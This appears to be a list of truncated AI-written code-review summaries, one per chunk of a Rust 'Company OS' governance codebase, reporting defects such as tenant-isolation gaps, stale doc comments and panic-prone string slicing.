- **c012** (Opus 5.5, 33 raw) `src/company_os/agent_transport_adapter.rs` → `src/company_os/attended_session.rs`: All four segments were read in full. The chunk is carefully commented governance code, but several defects hide under confident comments. The most important are the sqlx NULL-decode bug that makes llm-context return 500 for companies without context_markdown/hsmii_home, a fence-neutralization bypass with four `<` characters that the TS twin shares, last-owner checks that ignore the `adapter_type IS NULL` authority rule, and read handlers without a company read principal on tables that have no R…
- **c013** (Opus 5.5, 15 raw) `src/company_os/background_jobs.rs` → `src/company_os/board.rs`: The chunk is mostly careful, receipt-backed Postgres ledger code with thorough sqlx tests. The recurring weaknesses are batch loops where one bad row poisons or starves the whole sweep (reconcile_orphans, the bead-completion reconciler), doc comments left stale or attached to the wrong function after refactors (bead_correlation), and an external side effect done before authorization revalidation (the blob store). All six segments were read in full, and I checked RLS status, the stored procedure…
- **c014** (Opus 5.5, 39 raw) `src/company_os/bundle.rs` → `src/company_os/claim_preparation/eligibility.rs`: All 8 segments were read in full. The chunk is mostly carefully governed handler code (admission locks, receipts, durable claims), but business_data.rs is the weak spot: four receipts store subject_id with embedded JSON quotes, caller-supplied source_id and connector_id are never tenant-checked against single-column FKs, and the analytics 'forecast' is a hardcoded placeholder. A pattern repeats across files: GET projections (business-data summary, canonical promotions, CCIR list, and the bundle…
- **c015** (Opus 5.5, 20 raw) `src/company_os/cli_auth.rs` → `src/company_os/coding_worker_adapter.rs`: I read every line of all seven segments. The code-mode stack (driver, receipts, session, transport) is carefully evidenced, but its checkpoint admission is fail-closed without any recovery path: exec persists active_cell before its I/O and argument checks. As a result, an out-of-range yield_time_ms, a wait(terminate), an executor idle reap or a send rejection each permanently wedge the run's code mode, and HTTP long-poll cancellation is not cancel-safe against the executor's next(). coding_prim…
- **c016** (Opus 5.5, 19 raw) `src/company_os/coding_worker_runtime.rs` → `src/company_os/compaction_evidence.rs`: coding_worker_runtime.rs is dense, heavily commented, fail-closed orchestration code. Its main weaknesses are stale doc comments left over from before the vendor tier's clone was made read-only (lines 690, 1774, 2765). The real gap is that the vendor lane's 'authoritative' MCP evidence and reused clone are trusted even though the sandboxed CLI can write or influence them. colgrep_bridge.rs has several public helpers with no callers, and it makes blocking, untimed subprocess probes that reach as…
- **c017** (Opus 5.5, 24 raw) `src/company_os/compaction_guidelines.rs` → `src/company_os/company_memory.rs`: compaction_guidelines.rs is carefully commented, but its comments claim more than the wiring delivers. The governed route cannot apply compaction proposals at all (the generic apply requires a string `rule`), the applies row it writes always scores 1.0 and is never rollback-eligible, and the replay's evidence construction does not match the real line-based inventory. company_memory.rs has the most substantive issues: stale derived summaries after PATCH, the agent-memory addon missing the is_lat…
- **c018** (Opus 5.5, 24 raw) `src/company_os/company_memory_hybrid.rs` → `src/company_os/company_navigator/coverage.rs`: company_memory_hybrid.rs is a large multi-channel retrieval pipeline whose weak spots are its seams: HSM_MEMORY_RRF_WEIGHT_FTS/_VEC do nothing, a route-plan budget is computed but never read, the caller's `surface` is overridden, and the rerank stage truncates results and trusts external ids. The graph and community channels take an arbitrary first-2000-by-UUID node subset, and the BM25/dense caches serialize all tenants behind one global async lock with wrong-named eviction. The navigator cont…
- **c019** (Opus 5.5, 15 raw) `src/company_os/company_navigator/lifecycle.rs` → `src/company_os/company_resilience/attractor_semantics.rs`: The navigator lifecycle is carefully designed (receipt-derived state, admission plus safe-mode gate in admit_tx, separation of duties). Its main defects are replaying a redact_value-scrubbed receipt as the operand for the created task, and next_action guidance that does not match the idempotent execute path. company_ralph repeats the codebase's recurring byte-slice-on-String panic pattern and has a fragile reverse-scan verdict parser. The resilience and attractor code is well-bounded and valida…
- **c020** (Opus 5.5, 21 raw) `src/company_os/company_resilience/commands.rs` → `src/company_os/company_resilience/thresholds.rs`: The chunk is dense, carefully layered, record-only resilience code with strong idempotency and approval binding. The recurring weaknesses sit at seams: validation that disagrees with the DB or sibling modules (untrimmed stored values, stale enum allowlists, unvalidated boundary semantics), and SQL errors from the database functions mapped wholesale to 500. The background reconcilers share a systemic pattern of a fixed `ORDER BY id LIMIT N` company window with `?` aborting the whole pass; the ov…
- **c021** (Opus 5.5, 25 raw) `src/company_os/company_search.rs` → `src/company_os/connector_oauth/server_callback.rs`: All nine segments were read in full. The code is heavily commented and defensive, but several comments claim guarantees the code or its tests do not deliver: the search drift test validates against a dropped index, PER_KIND_CANDIDATES is smaller than MAX_LIMIT despite the comment, and skill trust can be reached with a keyless sha256-attestation. The clearest hard bug is the expression-pack frontmatter off-by-one at expression_pack.rs:133, which the module's own unit test (line 548) should catch…
- **c022** (Opus 5.5, 27 raw) `src/company_os/connectors.rs` → `src/company_os/control_plane.rs`: These are mostly HTTP handlers following the repo's handler-owned admission pattern: lock_mutation_authority_tx, revalidate, then a governed receipt. The recurring defects are that pattern applied inconsistently: revalidated actors are discarded in favour of body-supplied or hardcoded actors (context_map_promotion, context_repo, trigger created_by), governance inserts are wrapped in `let _ =` inside transactions (a silent rollback under Postgres COMMIT semantics), and side effects happen before…
- **c023** (Sonnet 5, 5 raw) `src/company_os/control_plane/command_storage.rs` → `src/company_os/cxo_insights.rs`: This chunk pairs a carefully-built Company OS control-plane offer/command/version-guard state machine (whose test suite explicitly documents and proves one intentionally-unreachable defensive check in reconcile.rs, so that was not re-flagged) with several standalone security-sensitive utilities — a Seatbelt-sandboxed staged shell adapter, a symlink-safe CoW clone primitive, and an OAuth credential refresh service — all of which are well-guarded against path/symlink escape and TOCTOU and carry s…
- **c024** (Sonnet 5, 2 raw) `src/company_os/daemon_auth.rs` → `src/company_os/decision_outcomes_http.rs`: This chunk covers Company OS's decision-episode governance stack (calibration reporting, decision-evidence validation, episode/outcome/action-binding HTTP adapters) plus daemon credential auth/scheduling and two smaller feature adapters (read-only DB-intelligence preview, Dead Star royalty ledger). Nearly all of it follows the codebase's canonical begin-tx / lock-mutation-authority / revalidate-admission / idempotency-register / governed-receipt pattern, backed by extensive matching sqlx::test …
- **c025** (Sonnet 5, 4 raw) `src/company_os/desktop_control.rs` → `src/company_os/dialogue_continuation.rs`: This chunk covers the desktop-control plane (HTTP surface + native local adapter + tests), the detached-tool-work host (memory + durable/Postgres-backed), the cross-tool diagnostics ingestion store, and the dialogue branch/fork/rewind/compact-continue HTTP surface. All eight files are unusually careful, defensive code: idempotency keys, FOR UPDATE row claims, generation fences, deterministic content-hash event ids, and explicit reconciliation states dominate. Most candidate "bugs" resolved into…
- **c026** (Sonnet 5, 4 raw) `src/company_os/dialogue_migration.rs` → `src/company_os/eval_harness.rs`: Chunk c026 is mostly well-engineered defensive Rust: dialogue_store.rs has real integrity chaining, quarantine/truncation recovery, and thorough tests; enterprise_context.rs, effective_guardrails.rs, dynamic_workflow.rs, email_control_plane.rs, dsh_adaptation_catalog.rs and eval_harness's claim-gated wrapper all use optimistic-concurrency versioning, strict input validation, and governed-mutation admission consistently. The few real defects found are narrow: a copy-pasted fixed call_id for lega…
- **c027** (Sonnet 5, 2 raw) `src/company_os/eval_packs.rs` → `src/company_os/executable_plan_runtime/replay.rs`: Chunk c027 covers the event-provenance/signature/schema-registry trio plus the executable-plan runtime scheduler and its replay adapter. The code is uniformly disciplined: transactional writes, advisory locks for idempotent effect starts, canonical digests for tamper-evidence, and extensive sqlx-backed tests exercising crash/recovery and reconciliation paths. No unsafe, FFI, or can1357-style code appears anywhere in this chunk. Only two genuine defects surfaced after full line-by-line reading; …
- **c028** (Sonnet 5, 4 raw) `src/company_os/executable_plan_store.rs` → `src/company_os/execution_intent.rs`: This chunk is unusually clean, defensive code: every SQL statement is parameterized, tenant/lease fencing is enforced with exact WHERE-clause identity checks plus advisory/row locks, and the file-level dead-code allowance in execution_controller.rs is explicitly justified by its own module doc comment (retired harness lane kept for compatibility tests and stale-run reconciliation). The harness lifecycle (start/renew/complete/fail/reap) is covered by an extensive Postgres-backed test suite inclu…
- **c029** (Sonnet 5, 5 raw) `src/company_os/execution_log.rs` → `src/company_os/extension_host.rs`: This chunk (execution_log.rs, executor_bridge.rs, expected_loss.rs, extension_artifacts.rs, extension_effects.rs, extension_host.rs) is comparatively well-engineered: heavy use of typed envelopes, digest-bound receipts, CAS state-version fences, and dual outer/inner (non-tx + tx) authorization checks, with strong sqlx-test coverage including concurrency/lock-order races. No high-severity logic, security, or swallowed-error defects were found; the two real issues are a mutex held across a slow o…
- **c030** (Sonnet 5, 5 raw) `src/company_os/extension_host_dispatch.rs` → `src/company_os/extension_registry.rs`: This chunk implements a carefully engineered extension host-call boundary, HTTP admission surface, and policy/provider-authority projection with consistent CAS-guarded transactions, digest-based tamper checks, and redacted governance receipts across dispatch, admission, and lifecycle paths; extension_host_dispatch.rs and extension_policy.rs in particular show no logic errors after close reading. The two real defects worth attention are systemic rather than typos: the entire provider-policy/prov…
- **c031** (Sonnet 5, 5 raw) `src/company_os/extension_rollout.rs` → `src/company_os/extension_trust.rs`: This chunk is mature, carefully transactional Company OS extension-governance code (manifest trust lifecycle, tenant rollout/canary/promotion, capability-scoped state CAS, telemetry recording, and HTTP/WebSocket/stdio lifecycle transport) with consistent FOR UPDATE/FOR SHARE locking and CAS-version discipline; concurrent-CAS behavior is explicitly tested and looked correct on inspection. The standout systemic issue is that the entire tenant-rollout admission/canary/promotion/provider-resolution…
- **c032** (Sonnet 5, 0 raw) `src/company_os/extension_wasi_broker.rs` → `src/company_os/flat_intake.rs`: Chunk c032 covers the external-adapter lane (wake dispatch, runner claim/progress/complete events, bridged-timeout reconciliation, the WASI host-operation broker, snapshot-lane reset, and flat-intake bead routing). The code is unusually well-hardened: every mutation path uses row-level locks in a fixed task-before-run order, idempotency keys are validated against a stored request identity before replay, receipt-then-transition ordering is explained in comments and covered by dedicated rollback …
- **c033** (Sonnet 5, 5 raw) `src/company_os/fleet_telemetry.rs` → `src/company_os/flywheel_outcome_lineage.rs`: Chunk c033 is the Agent Flywheel dynamics/calibration/context/outcome-lineage subsystem: read-only, heavily advisory-only reporting code (fleet telemetry ingest/heartbeat, flywheel dynamics/calibration/context HTTP reports, exploration-slate persistence, and outcome-lineage integration tests). The production code is unusually careful about tenant isolation, as-of/point-in-time correctness, and PII/secret redaction, and is backed by extensive, meaningful sqlx-integration tests (no vacuous assert…
- **c034** (Sonnet 5, 2 raw) `src/company_os/flywheel_selector.rs` → `src/company_os/flywheel_selector/choice_classes.rs`: Company OS flywheel task-selection and exploration-canary code: heavily governance/receipt-oriented with extensive defensive SQL, idempotency handling, and a large integration-test suite (choice_classes.rs and canary_tests.rs) that cross-checks tenant isolation, authority binding, and forged-evidence rejection at the DB level. The core scoring/gating logic in flywheel_selector.rs and the near-tie canary logic in canary.rs are internally consistent (cross-checked several apparent oddities, e.g. …
- **c035** (Sonnet 5, 1 raw) `src/company_os/flywheel_selector/claim_preparation_tests.rs` → `src/company_os/flywheel_selector/slate_integrity_tests/sealing.rs`: Chunk is unusually clean: exploration.rs's evaluate_assignment/RNG-binding logic and promotion.rs's threshold policy are carefully written with defensive fail-closed fallbacks, and every test file (claim_preparation_tests*, decision_identity_tests, promotion_tests, slate_integrity_tests*) is integration coverage against Postgres functions/triggers that exercises real invariants (tenant isolation, author-identity immutability, capacity reservation, temp-table/shadow-relation bypass attempts) rat…
- **c036** (Sonnet 5, 5 raw) `src/company_os/flywheel_selector/tests.rs` → `src/company_os/governed_diff_review.rs`: This chunk is Company OS governance/ledger plumbing (gateway inbound/outbound, goal-graph plan materialization, GEPA optimizer bridge, governance-revision lifecycle, governed analytics queries, and a governed diff-review Hashline anchor module) plus one large, well-constructed sqlx integration-test file for the flywheel selector; overall code quality is high, with careful fail-closed checks, append-only/idempotency discipline, and thorough tests, and the handful of genuine findings are minor ac…
- **c037** (Sonnet 5, 3 raw) `src/company_os/governed_effect.rs` → `src/company_os/http_api/auto_dispatch/tests/mixed_dependency_deadlock.rs`: This chunk is mature, heavily-tested governance/admission code (immutable effect binding, host-model authority, HITL learning) with extensive defensive checks, canonical digests, and explicitly documented KNOWN-GAP tradeoffs; most files (governed_execution_admission.rs, governed_prompt.rs, grounded_answer.rs, handoff_brief.rs, host_model_binding.rs, host_model_handoff.rs, http_api.rs, auto_dispatch.rs and its tests) showed no genuine defects on a full line read. The three findings reported are …
- **c038** (Sonnet 5, 0 raw) `src/company_os/http_api/background_scheduler_regression_tests.rs` → `src/company_os/http_commands.rs`: All four segments were read in full. families.rs is a clean, mechanical cfg-gated router-composition file with feature names verified against Cargo.toml (no mismatches). http_commands.rs is a well-structured two-transaction (admission-lock-then-release, execute, then receipt) HTTP handler with no use-after-move, swallowed errors, or off-by-one issues found; considered but did not report the documented lock-release-before-execute window as a defect since it is explicitly intentional per the code…
- **c039** (Sonnet 5, 11 raw) `src/company_os/http_companies.rs` → `src/company_os/http_companies.rs`: c039 is almost entirely conventional Axum/sqlx CRUD handlers for the companies/DRI/projects/issue-labels/AgentChat/news-digest surface, with a consistent pattern of opening a tx, calling lock_mutation_authority_tx + revalidate_mutation_admission_tx, then record_http_companies_receipt_tx (which correctly propagates errors with `?`). The genuine defects are (a) a handful of places that deviate from that established pattern with an ad hoc `let _ = sqlx::query(...)` or `.unwrap_or(0/default)` that …
- **c040** (Sonnet 5, 5 raw) `src/company_os/http_company_passport.rs` → `src/company_os/http_onboarding.rs`: Five HTTP handler modules for company creation/passport/onboarding/governance. Code is generally careful (append-only receipt chains, FOR UPDATE + version-fenced optimistic locking, redaction of caller payloads, bounded ZIP inspection), but the review surfaced one real authority-check regression (require_policy_admin_tx omits the adapter_type IS NULL filter that every sibling owner/admin check in the codebase applies) and one fail-open safety-mode design in onboarding policy normalization that …
- **c041** (Sonnet 5, 2 raw) `src/company_os/http_ops.rs` → `src/company_os/http_ops.rs`: This chunk is almost entirely security/authorization infrastructure for Company OS mutations: transport-bearer auth, principal-token admission, two very large static route-pattern registries (MUTATION_SCOPE_RULES and HANDLER_OWNED_ADMISSION_ROUTES) that classify ~250 API routes by required scope and by who owns the authority lock, plus global safe-mode gating — followed by background automation workers (auto-dispatch reconciliation, SLA escalation, stale/leaseless native-run reclaim with dead-l…
- **c042** (Sonnet 5, 3 raw) `src/company_os/http_ops.rs` → `src/company_os/http_ops.rs`: Roughly half the range (from ~line 6370 to EOF) is #[cfg(test)] modules — a large, unusually rigorous admission/authorization test suite whose comments explicitly document and fix previously-vacuous assertions; I found no remaining vacuous or wrong-target tests there. The non-test portion is uniform CRUD-style handlers (contract versions, connector presets, go-live checklist, improvement-run promotion gates, runtime budget enforcement) built on a consistent lock+revalidate+DML+receipt transacti…
- **c043** (Sonnet 5, 3 raw) `src/company_os/http_tasks.rs` → `src/company_os/http_tasks/governance_adoption_tests/evidence_class_tests.rs`: Chunk c043 (src/company_os/http_tasks.rs, 5739 lines, plus 3 governance_adoption_tests files, 464 lines total) is a heavily governance-instrumented Axum handler module: nearly every mutation goes through task_mutation_guard_tx, an authority lock, a governance-scoped receipt, and often an org-chart assignment fence, with careful comments explaining lock-ordering and deadlock-avoidance choices. The three test files are all genuine regression tests with concrete DB-state and event-payload assertio…
- **c044** (Sonnet 5, 0 raw) `src/company_os/http_tasks/governance_adoption_tests/mod.rs` → `src/company_os/http_tasks/terminal_break_glass.rs`: All three files are high-quality: terminal_break_glass.rs is a carefully documented, well-guarded handler (dual-pool auth + independent revalidation, both verified against cross-referenced helpers in http_tasks.rs and task_terminal_settlement.rs); the two test files are a dense, deliberately adversarial governance-regression suite (delegation scoping, org-chart-bounded assignment, idempotency replay, CAS/version fencing, secret redaction, injected-failure rollback, concurrent-write races) with …
- **c045** (Sonnet 5, 5 raw) `src/company_os/http_worker.rs` → `src/company_os/http_worker.rs`: This chunk (lines 1-4884 of http_worker.rs) is dense, heavily-commented Company OS native-worker admission/dispatch/settlement infrastructure — lock ordering, idempotent replay, lease reclaim, and terminal receipt logic are all documented with explicit rationale (including references to prior incidents like hsm-6j5k) and cross-checked against test fixtures. No high-severity logic bugs, dead code, or can1357-style constructs were found; the five findings reported are all real but modest: a gener…
- **c046** (Sonnet 5, 4 raw) `src/company_os/http_worker.rs` → `src/company_os/http_worker/telemetry_snapshot.rs`: This chunk is the second half of http_worker.rs (the native-worker dispatch/settlement state machine, execute_worker_with_authority through the end of the file) plus five small, well-factored helper modules under src/company_os/http_worker/. The dispatch code is dense but disciplined: almost every admission/settlement step has an explicit consistency check against the persisted execution_envelope (budget/agent identity, host-model binding, envelope digest, capability resolution), and refusals a…
- **c047** (Sonnet 5, 3 raw) `src/company_os/http_worker/tests.rs` → `src/company_os/http_worker/tests/task_authority_trigger_tests.rs`: This chunk is entirely test scaffolding for the native worker HTTP dispatch/settlement path (leases, reclaim, idempotent terminal replay, tenant isolation, telemetry authority, subagent/fork lineage). The code is unusually careful and self-aware: tests document known non-determinism (branch spend-evidence ordering), use RAII env-var guards in some places, and assert against exact SQL/source-text fragments to pin production invariants. No logic errors, dead code, security holes, or fabricated re…
- **c048** (Sonnet 5, 5 raw) `src/company_os/human_access/mod.rs` → `src/company_os/mcp_discovery.rs`: Chunk c048 is HTTP/domain modules under src/company_os/ (human access & device auth, improvement-episode attribution, integration-executor settlement seam, intelligence operator/signals, investor demo sandbox, ledger checkpoints, live scoring, markdown TOC, MCP discovery). Code quality is generally high: heavy use of governed-receipt/idempotency patterns, explicit transactions, and well-designed tests (especially ledger_checkpoints.rs and mcp_discovery.rs, which are careful tamper-evidence/conc…
- **c049** (Sonnet 5, 7 raw) `src/company_os/mcp_lifecycle.rs` → `src/company_os/mcp_transport.rs`: All three files were read in full (6,197 lines combined). The code is generally careful and well-documented (explicit security rationale in comments, bounded transports, redaction-aware receipts, optimistic-concurrency digest fencing), but chunk c049 surfaces one clear tenant-isolation/auth gap (an unauthenticated connector-registry read, in contrast to a sibling route in the same file that is authenticated) and one structurally dead feature area (the entire live-MCP-executor reconnect/elicitat…
- **c050** (Sonnet 5, 2 raw) `src/company_os/memory_admission.rs` → `src/company_os/memory_engine.rs`: memory_admission.rs and memory_communities.rs (+ their test module) are mature, heavily property-tested governance code with tight fail-closed invariants (tenant isolation, lineage verification, deterministic clustering/hashing); no genuine defects found there after full line-by-line reading. memory_arbitrator.rs (2966 lines, fully read) is similarly disciplined — admission/quarantine/supersession/consolidation paths are covered by an extensive sqlx::test suite and I found no logic errors, only…
- **c051** (Sonnet 5, 6 raw) `src/company_os/memory_jsonld.rs` → `src/company_os/native_api.rs`: Chunk c051 (13 files, ~5,800 lines) is mature, heavily-reviewed governance/memory code with extensive sqlx::test coverage, explicit fail-closed defaults, and audit receipts on almost every mutation; most of the review-heavy files (model_governance.rs, model_gateway.rs's guardrail-contract paths, model_escalation.rs) show evidence of prior review passes (inline "review finding AG-2" style comments). The genuine defects found are narrower: a byte/char-length confusion in memory_summaries.rs that …
- **c052** (Sonnet 5, 3 raw) `src/company_os/native_runtime_adapter.rs` → `src/company_os/operator_utilities.rs`: Chunk c052 is unusually clean: extensive SSRF/tenant/credential-scoping tests, deliberate documentation of intentionally-dead branches (operator_turn_routing.rs), fail-closed defaults everywhere, and no TODO/unimplemented/dead_code markers across any of the 10 files. The openapi_connector.rs and native_runtime_adapter.rs files show careful TOCTOU/optimistic-concurrency handling (updated_at version checks) and explicit comments justifying non-obvious choices (e.g. utf16_len, cassette capture ord…
- **c053** (Sonnet 5, 5 raw) `src/company_os/otel_projection.rs` → `src/company_os/paperclip_import.rs`: This chunk is well-documented, transactionally careful Company OS code (advisory locks, FOR UPDATE, idempotency keys, immutable-content conflict checks) with no can1357-style unsafe/FFI/raw-syscall code anywhere. The two pack_registry.rs read handlers stand out as a systemic outlier against this same crate's otherwise-consistent require_company_read_principal tenant-isolation pattern, and paperclip_import.rs has a concrete byte-vs-char-boundary panic; the otel_projection.rs and pack_registry.rs…
- **c054** (Sonnet 5, 5 raw) `src/company_os/paperclip_parity.rs` → `src/company_os/promotion_gates.rs`: Chunk c054 is dominated by well-structured, heavily governance-wrapped HTTP handlers (paperclip_parity.rs, papercuts.rs, patch_registry.rs) that consistently use tenant transactions, admission revalidation, and governed receipts; production_readiness.rs and most of promotion_gates.rs are static policy-as-data modules with meaningful (non-trivial) tests. The two most consequential defects are: (1) the "unified receipts timeline" silently breaks its own chronological-ordering guarantee because te…
- **c055** (Sonnet 5, 3 raw) `src/company_os/promotion_registry.rs` → `src/company_os/reading_generation/tests.rs`: This chunk covers governance/safety-critical modules (promotion gating, prompt-receipt binding, provider-cassette redaction, the quality ratchet, Bedrock/Step Functions provider crash-recovery, and the reading-diff compiler) that are unusually well-documented and defensively tested, with most functions failing closed and backed by targeted regression tests (several explicitly proving a real defect would be caught, e.g. the ratchet's moving-baseline-drift test and the reading-diff move-symmetry/…
- **c056** (Sonnet 5, 8 raw) `src/company_os/reading_store.rs` → `src/company_os/research_workflow.rs`: Chunk c056 covers reading_store, region_promotion_gate, region_runtime, replanner, reputation (3 modules), and research_workflow — all governance/replay/promotion-gate machinery with heavy transactional-fencing discipline (advisory locks, lease generations, ON CONFLICT ... WHERE fencing, append-only event ledgers). The dominant defect pattern is not memory-unsafety or obvious off-by-ones but a handful of places where a test's premise silently diverges from what the production code actually impl…
- **c057** (Sonnet 5, 4 raw) `src/company_os/research_workflow/tests.rs` → `src/company_os/review_artifacts.rs`: Chunk c057 covers a research-workflow test file, a retention-deletion daemon, and the two durable/HTTP modules backing governed review annotations. research_workflow/tests.rs and retention_collector.rs are clean (thorough fail-closed batch-delete logic, correct idempotent receipts, no stray unwraps in production paths) — no findings. review_annotation_store.rs and review_artifacts.rs are otherwise careful about tenant isolation, idempotency, and fail-closed capability revalidation, but revise_a…
- **c058** (Sonnet 5, 1 raw) `src/company_os/review_calibration.rs` → `src/company_os/review_intelligence.rs`: Chunk c058 (review_calibration.rs/store + review_delivery.rs/store + review_intelligence.rs, ~6.6k lines) is a mature, heavily-guarded subsystem: append-only ledgers, human-owner-only promotion gates, deterministic re-derived payload digests compared byte-for-byte before persistence, and an unusually thorough test suite that actively tries direct-SQL bypasses, stale leases, forged hunks, and RLS/grant narrowing. I found no logic-error, security, swallowed-error, or stub/fake issues that survive…
- **c059** (Sonnet 5, 2 raw) `src/company_os/review_manifest.rs` → `src/company_os/risk_posture.rs`: This chunk (Review Control Tower intelligence layer: manifest parsing, review-map validation/persistence, readiness scoring, rollout eval, risk posture) is well-defended overall -- lots of exact-digest binding checks, deny_unknown_fields, bounded lengths, and fail-closed defaults (risk_posture's unknown-level-is-lockdown is a good example). The one clear functional bug found (review_maps.rs's evidence-must-be-empty storage check) is a case where a security-looking invariant is actually inverted…
- **c060** (Sonnet 5, 3 raw) `src/company_os/rlm_repl.rs` → `src/company_os/run_advisor.rs`: This chunk (RLM REPL executor loop/settlement, its HTTP tool bridge + registered-Plan adapter, and the run-advisor note poster) is unusually well-tested and heavily commented, with explicit rationale for several intentional trade-offs (TOCTOU window on the advisor enable switch, always-cleanup executor sources pending Task 7). No high-severity correctness, security, or swallowed-error defects were found; the two concrete findings are a dead "waiting" status path in the RLM step loop and a cosme…
- **c061** (Sonnet 5, 4 raw) `src/company_os/run_capability_actions.rs` → `src/company_os/run_execution_events/tests/worker_prompt_delivery.rs`: Chunk c061 covers the native-action online-authorization/settlement layer (run_capability_actions.rs), the signing-key adapter (run_capability_grant.rs), the run execution-event ledger (run_execution_events.rs), and one small test file. The code is unusually careful for this codebase: extensive fail-closed checks, append-only/immutable-ledger discipline, and a large sqlx test suite covering idempotency, tenancy isolation, settlement races, and doorbell approval flows. Defects found are narrow r…
- **c062** (Sonnet 5, 2 raw) `src/company_os/run_fork.rs` → `src/company_os/run_steer.rs`: Chunk c062 (run_fork.rs, run_fork/flywheel_gate.rs, run_fork_execution.rs, run_status.rs, run_steer.rs) is unusually well-documented and heavily property-tested Company OS ledger/dispatch code; run_status.rs in particular is a clean, self-contained authority module with no issues. The two findings above are the only genuine defects found after full line-by-line reading and grep-based use-checks against both the snapshot and the live repo; everything else checked (advisory-lock idempotency keys,…
- **c063** (Sonnet 5, 4 raw) `src/company_os/run_story.rs` → `src/company_os/runtime_control_protocol.rs`: Chunk c063 is mostly well-engineered, heavily-commented, defensively-tested Company OS runtime/control code (bounded pagination, redaction, idempotency, capability-bound protocol validation) with extensive sqlx-backed tests that assert exact masking/idempotency/rollback behavior. The one systemic defect found is in the giant run_story.rs projection query: the fork/branch evidence-pack subquery correctly gates spend/workspace/terminal evidence on the *branch's own* run status (via branch_spend_r…
- **c064** (Sonnet 5, 5 raw) `src/company_os/runtime_daemons.rs` → `src/company_os/runtime_policy_deltas.rs`: This chunk covers the runtime-daemon registry, the versioned RuntimeEventV2 envelope, mesh-style executor dispatch, and the RuntimePolicy propose/verify/review/activate/rollback governance pipeline. The code is generally unusually defensive (transactional governance receipts, digest-bound eval/canary gating, explicit forged-identity and rollback tests), but the RuntimePolicy activation pipeline has a real separation-of-duties gap: review-approval is never required to come from a principal disti…
- **c065** (Sonnet 5, 3 raw) `src/company_os/scenario_lab.rs` → `src/company_os/searxng.rs`: Chunk c065 covers the Scenario Lab / Workflow Economics subsystem (scenario_lab.rs + its economics.rs and economics_conversation.rs submodules), schema_catalog.rs, and searxng.rs. The Scenario Lab / economics code is unusually defensive: governance locking matches the central guard's order, caller-claimed provenance is quarantined against the cited evidence snapshot, economics reports are append-only via DB triggers, and confirmation nonces are single-use and digest-bound — extensive tests exer…
- **c066** (Sonnet 5, 3 raw) `src/company_os/self_improvement.rs` → `src/company_os/self_improvement/optimizer_tests.rs`: This chunk covers the self-improvement loop's core: proposal generation, statistical+trace-replay+candidate-effect gating, apply/rollback, and weekly nudges. The code is unusually mature — extensive rationale comments explaining prior bugs and why the current shape exists, careful transaction/lock discipline (FOR UPDATE/FOR SHARE used deliberately elsewhere), a cryptographically-sealed replay-evidence fixture with meaningful negative tests (candidate_effect/replay.rs), and regression tests that…
- **c067** (Sonnet 5, 2 raw) `src/company_os/self_improvement/tests.rs` → `src/company_os/shared_packages.rs`: This chunk (c067) is notably high quality. self_improvement/tests.rs (2361 lines), shared_packages.rs, setup_readiness.rs, session_projection.rs, session_kernel.rs, and separate_verifier.rs all show careful, evidence-driven engineering: money/security invariants (idempotency, tenant isolation, receipt/rollback atomicity, do-not-revert protection) are enforced in SQL/constraints and exercised with targeted regression tests, several of which document real historical bugs they were written to catc…
- **c068** (Sonnet 5, 7 raw) `src/company_os/signing_broker.rs` → `src/company_os/structured_runtime.rs`: This chunk is state-first execution, spend/signing/skill infrastructure for Company OS — overall the code is unusually careful (documented invariants, SAFETY comments, tenant-context transactions, idempotency digests, advisory locks for concurrency, and tests that assert the negative case). The two systemic issues are (1) several read-only GET handlers (snapshot_service.rs, store_promotion.rs) rely only on the deployment-wide transport bearer token via verify_company/no check at all, instead of…
- **c069** (Sonnet 5, 1 raw) `src/company_os/subagent_delegation.rs` → `src/company_os/tenant.rs`: This chunk is unusually clean: subagent_delegation.rs and task_terminal_settlement.rs are dense, carefully-designed state-machine/ledger code (idempotency keys, advisory-tree locks, append-only/immutable-row DB guards, exact run/generation binding) each backed by thorough sqlx regression tests that assert real DB state, concurrency races, and fail-closed paths rather than vacuous conditions; task_evidence.rs and task_state.rs are similarly rigorous with exhaustive transition-table tests. The on…
- **c070** (Sonnet 5, 6 raw) `src/company_os/tool_catalog.rs` → `src/company_os/trace_query.rs`: This chunk (tool_catalog + its reconciliation submodule, the private tool-cycle journal, the trace-derivation reconciler/reflex bridge, and the read-only OpenSearch trace-query route) is unusually careful, defense-in-depth Rust: consistent handler-owned admission/revalidation-in-tx locking, append-only encrypted journals with digest/metadata self-checks, and tenant-scoped PPL compilation that only narrows via sequential pipes. The real defects found are narrow: one heuristic error-taxonomy clas…
- **c071** (Sonnet 5, 7 raw) `src/company_os/trace_router.rs` → `src/company_os/trace_skill_promotion/dispatch_fence_tests.rs`: Chunk c071 is dominated by two files: trace_router.rs (a small-model routing policy engine with heavy governance/evidence-projection scaffolding around each decision) and trace_skill_promotion.rs (a trace-to-skill promotion pipeline enforcing four-eyes review, exact-rerun binding, and multi-task regression evidence before promoting a skill). Both are extremely defensive about DB-transaction-scoped authorization and audit receipts, and the two associated test files assert concrete, meaningful ou…
- **c072** (Sonnet 5, 8 raw) `src/company_os/trace_store.rs` → `src/company_os/ttsr_runtime/http.rs`: This chunk covers the TTSR (Test-Time Self-Reflection) training-isolation subsystem (ttsr.rs, ttsr/process_adapter.rs, ttsr/tests.rs, ttsr_runtime.rs, ttsr_runtime/http.rs) plus the trace/observability subsystem (trace_store.rs, trace_stream.rs, traces.rs) and trigger/webhook delivery (trigger_delivery.rs). Overall the code is unusually careful: digest-pinned inputs, TOCTOU-aware dev/inode re-checks around file opens, fail-closed constant-time webhook secret comparison, and thorough adapter tes…
- **c073** (Sonnet 5, 3 raw) `src/company_os/ttsr_runtime/worker.rs` → `src/company_os/validator_runner.rs`: This chunk is Company OS governance/coordination plumbing: a validation-claim broker (acquire/heartbeat/complete/fail over a Postgres-fenced claim+generation model, plus its governed HTTP surface), a governed TTSR (trainer) background worker with heartbeat-guarded execution/cleanup/release loops, a deterministic prompt-shaping controller, and a validator-invocation identity/receipt type. The transactional fencing (claim_generation, row-locking UPDATEs, StaleOrUnowned checks) is consistently and…
- **c074** (Sonnet 5, 2 raw) `src/company_os/vcs_backend.rs` → `src/company_os/vcs_backend.rs`: Entire 6235-line file read line-by-line as a single chunk. The code is exceptionally hardened and already carries extensive inline review history (findings F1-F4, C1-C2, I1, I3 with fixes and regression tests for each: TOCTOU on git/jj config, index skip-worktree masking, gitignore-concealed subtrees, unframed hash preimages, forged deserialization, jj repo-config template-alias forgery, etc.). I could not find any new logic-error, swallowed-error, security, or concurrency defect beyond what th…
